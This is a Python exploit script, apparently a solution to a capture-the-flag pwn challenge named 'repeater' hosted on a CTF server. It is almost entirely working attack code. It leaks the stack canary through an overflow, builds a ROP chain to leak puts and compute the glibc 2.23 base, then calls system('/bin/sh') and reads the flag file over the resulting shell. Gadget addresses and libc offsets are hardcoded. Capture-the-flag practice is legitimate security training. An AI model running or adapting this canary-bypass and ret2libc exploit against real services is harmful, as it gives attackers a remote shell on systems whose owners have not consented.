#!/usr/bin/env python3
# repeater 远程打靶 —— 宿主机直连（标准库），canary leak + ret2libc (glibc 2.23)
import socket, ssl, time, struct

host = "osxsmbgal5ne44wreneqdsonwi.env.ctf2.wetolink.com"
ip = "117.21.200.176"
port = 9997

POP_RDI = 0x400933
RET = 0x4005f9
MAIN = 0x4007d9
PUTS_PLT = 0x400610
PUTS_GOT = 0x601018

# glibc 2.23 (libc6_2.23-0ubuntu11.3_amd64)
PUTS_OFF = 0x6f6a0
SYSTEM_OFF = 0x453a0
BINSH_OFF = 0x18ce57

def p64(x):
    return struct.pack("<Q", x)

def u64(b):
    return struct.unpack("<Q", b.ljust(8, b"\x00"))[0]

def connect():
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    return ctx.wrap_socket(socket.create_connection((ip, port), timeout=15), server_hostname=host)

def recv_until(s, marker, timeout=8):
    data = b""
    s.settimeout(timeout)
    while not data.endswith(marker):
        try:
            d = s.recv(1)
        except Exception:
            break
        if not d:
            break
        data += d
    return data

s = connect()

# ---- stage 1: leak canary ----
recv_until(s, b"Please enter it to me:")
s.sendall(b"A" * 40 + b"B")
leak = recv_until(s, b"\n")
canary = b"\x00" + leak[41:48]
print("[+] canary =", hex(u64(canary)))

recv_until(s, b"Do you want to continue?")
s.sendall(b"0\n")

# ---- stage 2: leak puts ----
recv_until(s, b"Please enter it to me:")
payload = b"A" * 40 + canary + b"B" * 8 + p64(POP_RDI) + p64(PUTS_GOT) + p64(PUTS_PLT) + p64(MAIN)
s.sendall(payload)
recv_until(s, b"Do you want to continue?")
s.sendall(b"1\n")

recv_until(s, b"hah,you are so stupid!!!\n")
puts_addr = u64(recv_until(s, b"\n").rstrip(b"\n"))
libc_base = puts_addr - PUTS_OFF
system = libc_base + SYSTEM_OFF
binsh = libc_base + BINSH_OFF
print("[+] puts   =", hex(puts_addr))
print("[+] libc   =", hex(libc_base))
print("[+] system =", hex(system))
print("[+] binsh  =", hex(binsh))

# ---- stage 3: system("/bin/sh") ----
recv_until(s, b"Please enter it to me:")
payload = b"A" * 40 + canary + b"B" * 8 + p64(RET) + p64(POP_RDI) + p64(binsh) + p64(system)
s.sendall(payload)
recv_until(s, b"Do you want to continue?")
s.sendall(b"1\n")

time.sleep(0.5)
s.sendall(b"cat /flag* 2>&1; echo DONE\n")
time.sleep(1)
out = b""
s.settimeout(2)
try:
    while True:
        d = s.recv(4096)
        if not d:
            break
        out += d
except Exception:
    pass
print("=== OUTPUT ===")
print(out.decode(errors='replace'))
s.close()
